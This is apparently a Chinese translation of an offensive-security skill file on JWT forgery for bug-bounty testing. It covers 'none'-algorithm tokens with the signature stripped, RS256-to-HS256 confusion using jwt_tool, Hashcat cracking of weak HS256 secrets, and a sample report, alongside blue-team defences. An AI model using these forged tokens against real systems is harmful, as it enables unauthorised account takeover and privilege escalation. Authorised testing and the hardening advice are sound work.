---
name: jwt-forgery-algorithm-confusion
title: JWT 伪造与算法混淆
description: 通过算法混淆（例如 RS256 改为 HS256）、"none" 算法攻击以及签名剥离来利用 JSON Web Token（JWT）的实现缺陷。使用本技能伪造管理令牌，并在 REST API 与现代 Web 应用上实现未认证的账户接管（ATO）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [jwt, cryptography, algorithm-confusion, authentication-bypass, api-security, bug-hunting]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/api-security/jwt-forgery-algorithm-confusion/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# JWT 伪造与算法混淆

## 使用场景
- 当 HTTP 请求使用 `Authorization: Bearer <token>`，且该令牌由三段以句点分隔的 base64url 编码字符串组成（`header.payload.signature`）时。
- 当遇到在令牌载荷中直接存储用户标识或角色（例如 `{"role": "user", "uid": 12}`）的无状态认证机制时。
- 用于通过伪造声明管理员身份的令牌签名来提升用户权限。


## 前置条件
- 来自漏洞赏金项目的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：解码与检查

```text
# 概念：JWT 不过是 Base64URL 编码的 JSON。无需密钥即可读取其内容。

# 1. 基础 JWT 结构：
# HEADER.PAYLOAD.SIGNATURE
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4ifQ.H0C3aXZ5K...

# 2. 使用 jwt.io、Burp Suite（JSON Web Tokens 扩展）或 Base64 解码
HEADER:  {"alg": "RS256", "typ": "JWT"}
PAYLOAD: {"user": "hacker", "role": "guest", "exp": 171822211}

# 3. 确定你的目标操纵
如果将 `"guest"` 改为 `"admin"`，签名会立即失效。我们必须伪造有效签名。
```

### 阶段 2："None" 算法攻击

```text
# 概念：某些 JWT 库不安全地信任头部声明的 "alg"。
# 如果我们将算法改为 "none"，库会认为不需要签名。

# 1. 修改头部以声明 "none"
{"alg": "none", "typ": "JWT"} -> eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0

# 2. 修改载荷以提升权限
{"user": "hacker", "role": "admin"} -> eyJ1c2VyIjoiaGFja2VyIiwicm9sZSI6ImFkbWluIn0

# 3. 组装并剥离签名
# 注意末尾的句点。必须保留该句点以表示载荷部分已结束，但省略签名。
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyIjoiaGFja2VyIiwicm9sZSI6ImFkbWluIn0.

# 4. 尝试发起请求。
GET /admin/dashboard HTTP/1.1
Authorization: Bearer eyJhbG...

# 绕过：如果后端过滤 `none`，则对大小写进行模糊测试：`None`、`NONE`、`nOnE`。
```

### 阶段 3：算法混淆攻击（RS256 -> HS256）

```text
# 概念：RS256 使用非对称密钥（公钥验证，私钥签名）。
# HS256 使用对称密钥（同一个密钥既用于签名也用于验证）。
# 缺陷：如果攻击者将头部从 RS256 改为 HS256，服务器会不安全地使用其公钥
# 作为"对称密钥"来验证令牌。
# 由于公钥通常可访问（例如在 `/jwks.json` 上），攻击者可以使用公钥签名令牌！

# 1. 获取应用暴露的公钥
GET /.well-known/jwks.json
# 将其保存为 `public.pem`。

# 2. 构造恶意令牌载荷
Header: {"alg": "HS256"}
Payload: {"role": "admin"}

# 3. 使用公钥作为 HMAC 密钥对其进行签名（通过 jwt-tool）
python3 jwt_tool.py -I -hc alg -hv HS256 -S hs256 -k public.pem <Original_JWT>

# 4. 服务器收到 HS256 令牌，从内存加载公钥（原本期望验证 RS256 令牌），
# 将公钥结构当作字符串执行 HS256 HMAC 运算，并验证了你的令牌！
```

### 阶段 4：离线密钥破解（HS256）

```bash
# 概念：开发者常常为 HS256 令牌使用极其薄弱的密钥字符串，如 "secret123"。

# 1. 将你的 JWT 保存到文件（token.txt）
# 2. 使用 Hashcat 破解签名密钥。
hashcat -a 0 -m 16500 token.txt rockyou.txt

# 3. 如果破解成功（例如密钥是 "apple"），即可签发自家的管理令牌。
python3 jwt_tool.py -I -S hs256 -p "apple" <Original_JWT>
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[捕获 JWT 令牌] --> B{头部算法是什么？}
    B -->|RS256| C[尝试使用公钥进行 RS256 -> HS256 算法混淆]
    B -->|HS256| D[尝试通过 Hashcat 进行离线爆破]
    B -->|任意| E[尝试 'none' 算法绕过与签名剥离]
    C -->|成功| F[伪造有效的管理令牌]
    D -->|成功| F
    E -->|成功| F
```


## 🔵 蓝队检测与防御
- **硬编码算法**：绝不要盲目信任传入 JWT 头部中声明的 `"alg"` 参数。验证 API 调用必须严格硬编码预期的算法。
  - 存在漏洞：`jwt.verify(token, key)`（自动从头部提取算法）
  - 安全：`jwt.verify(token, key, algorithms=["RS256"])`（如果令牌试图切换为 None 或 HS256 则抛出异常）
- **强密钥**：如果使用对称 HS256，请通过密码学方式生成至少具有 256 位熵的随机密钥。人类可读的字符串容易受到离线、极其快速的 Hashcat GPU 破解。
- **库更新**：经典的 "none" 与算法混淆攻击利用的是较旧、已弃用 JWT 库（2018 年之前）中的逻辑缺陷。确保所有依赖均已修补。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| JWT | JSON Web Token；一种紧凑、URL 安全的方式，用于在双方之间安全地表示声明（认证数据） |
| Base64URL | Base64 编码的变体，使用 Web 安全字符集（省略 `+` 与 `/`），避免 HTTP 头部中的解析错误 |
| JWKS | JSON Web Key Set；OAuth 提供方常暴露的端点，用于公开数学验证 JWT 签名所用的密码学公钥 |
| HMAC | 基于哈希的消息认证码；使用共享密钥（HS256）提供数据完整性与真实性 |

## 输出格式
```
漏洞赏金报告：通过 JWT 算法混淆实现认证绕过
====================================================================
漏洞：授权绕过（算法混淆 RS256 -> HS256）
严重程度：严重（CVSS 9.1）
目标：`Authorization: Bearer <token>` 验证微服务

描述：
该认证微服务依赖存在漏洞的 `python-jwt v2.0.1` 库。虽然应用签发 RSA 256 生成的令牌，但它在验证阶段不安全地解析 `alg` 头部。

通过从 `https://target.com/.well-known/jwks.json` 下载目标的公钥，将 JWT 头部改为使用对称算法 `HS256`，随后在本地使用公钥文件作为 HMAC 字符串对令牌签名，攻击者可以在数学上伪造有效的授权令牌。

复现步骤：
1. 捕获普通用户 JWT。
2. 获取目标公钥证书 `pub.pem`。
3. 构造载荷：`{"role": "superuser", "id": 1}`。
4. 使用 jwt-tool 执行令牌生成：
   `python3 jwt_tool.py -I -hc alg -hv HS256 -S hs256 -k pub.pem <jwt>`
5. 将新铸造的令牌提交至 `/api/v1/billing` 端点。

影响：
未认证的严重垂直权限提升。攻击者可以充当任意管理员用户。
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[JWT 攻击](https://portswigger.net/web-security/jwt)
- OWASP：[JSON Web Token (JWT) 漏洞](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/06-Session_Management_Testing/10-Testing_JSON_Web_Tokens)
- jwt-tool：[工具仓库](https://github.com/ticarpi/jwt_tool)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/api-security/jwt-forgery-algorithm-confusion/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
